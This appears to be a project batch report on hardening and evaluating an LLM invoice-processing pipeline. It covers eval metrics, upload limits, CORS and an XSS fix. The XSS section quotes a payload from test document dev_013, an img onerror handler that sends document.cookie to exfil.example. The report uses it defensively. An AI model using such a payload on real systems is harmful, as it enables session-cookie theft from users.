# B7: Hardening and evaluation

> **Goal:** close the remaining hostile-input holes in the API and UI, and replace the starter's "94% field accuracy" with an evaluation that measures what Meridian cares about.
> **Status:** ✅ done. Evidence is in [`../evidence/b7/`](../evidence/b7/). Final predictions are in `submission/predictions_dev.jsonl` and `predictions_disputed.jsonl`.

## At a glance: starter vs final, same model (Claude Haiku 5.5), 24 dev documents

| Metric | Starter (`822d44e`) | Final (Haiku 5.5 + Opus 5.5 escalation) |
|---|---|---|
| Lines written | **0/24** (every document crashed; the batch skips crashes) | **24/24** |
| **Missed reviews** (needed review, not routed to review) | **13/13** (no line at all) | **0/13** |
| Extra reviews | 0/11 (nothing written) | 0/11 |
| Exact review reasons | 0/24 | **24/24** |
| Required approvals correct | 0/24 | **24/24** |
| Cost per document | not measurable (calls made, never recorded) | **₹0.048** |
| Latency p50 / p95 | not measurable | **3.8 s / 4.8 s** |
| The starter's own `run_eval.py` | **`ZeroDivisionError`**: 0 documents scored | (replaced) |

The same eval scores both columns ([final](../evidence/b7/eval_final.txt), [starter](../evidence/b7/eval_starter_haiku.txt)). Run to run, two separate Haiku runs gave identical routing: 0/13 missed, 24/24 exact, ₹0.048, p95 4.7 s and 4.8 s ([log](../evidence/b7/variance_two_haiku_runs.txt)).

## What the "94%" measured

- **The metric itself:** the starter's `eval/run_eval.py` counted per-field string matches over 12 fields (document type, supplier, GSTIN, number, date, currency, five amounts, PO). It **never scored routing**: `needs_review`, `review_reasons` and `required_approvals` weren't checked at all.
- **Failures were dropped:** any document that raised was skipped and left the denominator.
- **Leaked examples:** dev_001–003 were in the prompt as few-shot examples, with their labels.
- **On today's models it can't be reproduced.** Opus 5.5 and Haiku 5.5 both wrap their JSON in ```` ```json ```` fences, the starter's `json.loads` fails on every document, every document is skipped, and the script divides by zero ([log](../evidence/b7/starter_run_eval_on_haiku.txt)). On Opus, all 6 documents tried in B1 failed the same way.
- **Re-scored honestly** (failures counted as wrong, dev_001–003 removed), the starter scores **0/252 = 0%** on Haiku.
- **The same field metric on the final pipeline:** 287/288 = 99.7% the starter's way, and 251/252 = 99.6% honestly. The single mismatch is dev_015's invoice number, returned as printed (`SIS / 26-27 / 0018`) where the label is normalized (`SIS/26-27/0018`). OUTPUT_CONTRACT asks for "as printed", so this is arguably a label issue.

## Issues

### 13 · Stored XSS through `notes`
- **Problem:** `App.tsx` rendered the document's `notes` with `dangerouslySetInnerHTML`. dev_013's remarks contain `<img src=x onerror="fetch('https://exfil.example/c?d='+document.cookie)">`, which would run in a reviewer's browser.
- **Fix:** notes are rendered as plain text (React escapes them), with `white-space: pre-wrap`. The raw document is still kept verbatim for audit (§5.3), returned as JSON data, and flagged `suspicious_content` (B1).
- **Proof:** `test_frontend_never_renders_document_text_as_html` scans `frontend/src` for `dangerouslySetInnerHTML`, `innerHTML =` and `insertAdjacentHTML`. Also see `test_markup_in_a_document_is_returned_as_data_and_flagged`. `npm run build` passes. Manual check: upload `dev_013.txt`; the remark shows the literal `<img …>` text and no request goes to `exfil.example`.

### 27 · Upload limits and CORS
- **Problem:**
  - Any file type was accepted.
  - A non-UTF-8 file crashed with a 500.
  - There was no size limit.
  - CORS allowed `*`.
- **Fix:**
  - **File types:** only `.txt`, `.eml` and `.json` (415 otherwise), the same set the batch command accepts.
  - **Size:** at most `LEDGERLINE_MAX_UPLOAD_BYTES` (1 MB by default, 413 above it). Only `limit + 1` bytes are read.
  - **Encoding:** a non-UTF-8 file is a clear 422 ("re-export it as UTF-8"), not a 500.
  - **CORS:** limited to `LEDGERLINE_CORS_ORIGINS` (default `http://localhost:5173`), with GET/POST and the two headers the UI sends.
- **Proof:** see `test_oversized_upload_is_refused`, `test_upload_at_the_limit_is_accepted`, `test_non_utf8_upload_is_a_clear_error_not_a_500`, `test_unsupported_file_types_are_refused` (4 cases), `test_cors_allows_the_ui_origin` and `test_cors_refuses_other_origins`.

### 18 · The eval measured the wrong thing
- **Fix:** `ledgerline/evaluation.py`, used by `eval/run_eval.py` (`make eval`):
  - **Headline:** missed reviews.
  - **Also scored:** extra reviews, exact reason sets, per-reason precision and recall, required approvals and `processing_error` count.
  - **Cost and latency:** cost per document (₹) and p50/p95 latency from real usage.
  - **Failures count:** a missing line counts as a failure, and as a missed review if the document needed one.
  - **The starter's metric,** computed both ways.
  - **A production projection** at 3,000 documents a month, 13% needing review, and ₹85 per unnecessary review.
  - **No model needed:** `--predictions` scores an existing file without calling the model.
- **Proof:** `tests/test_evaluation.py` (11 tests: missed review headline, missing line = failure, per-reason P/R, cost and latency, starter vs honest metric, projection).

### 29 · Tests missed what matters
- **Status:** covered across B1–B7. The suite went from 46 tests (none on routing, approvals or payments) to **529**: routing and injection, grounding, failures, approvals and payments, identity and duplicates, policy rules, money, privacy and cost, hardening, evaluation. Each batch's tests were run against the commit before it, and failed there (see each batch report).

## Production view, at Meridian's volume (from the final run; see `EVAL_REPORT.md` for caveats)

| | Per month (3,000 documents, ~390 needing review) |
|---|---|
| Expected missed reviews at the dev-set rate | 0 (0/13 observed) |
| Expected unnecessary reviews | 0 (0/11 observed); each would cost ₹85 of AP time |
| LLM cost | ≈ ₹144 (₹0.048 × 3,000) |

**The dev set is 24 documents, deliberately rich in problem cases.** Zero misses out of 13 is not proof that the miss rate is zero.

## Not covered by B7
- **`EVAL_REPORT.md` itself.** It needs the recommendation and any label disagreements, which are your call. The numbers above and in `evidence/b7/` are ready for it.
- **`predictions_disputed.jsonl` was produced without any Part 2 flags,** because the rulings aren't written yet. Regenerate it with your flags switched on.
- **Authenticated sessions and SSO, and a real treasury hand-off,** remain out of scope (see the B2 report).
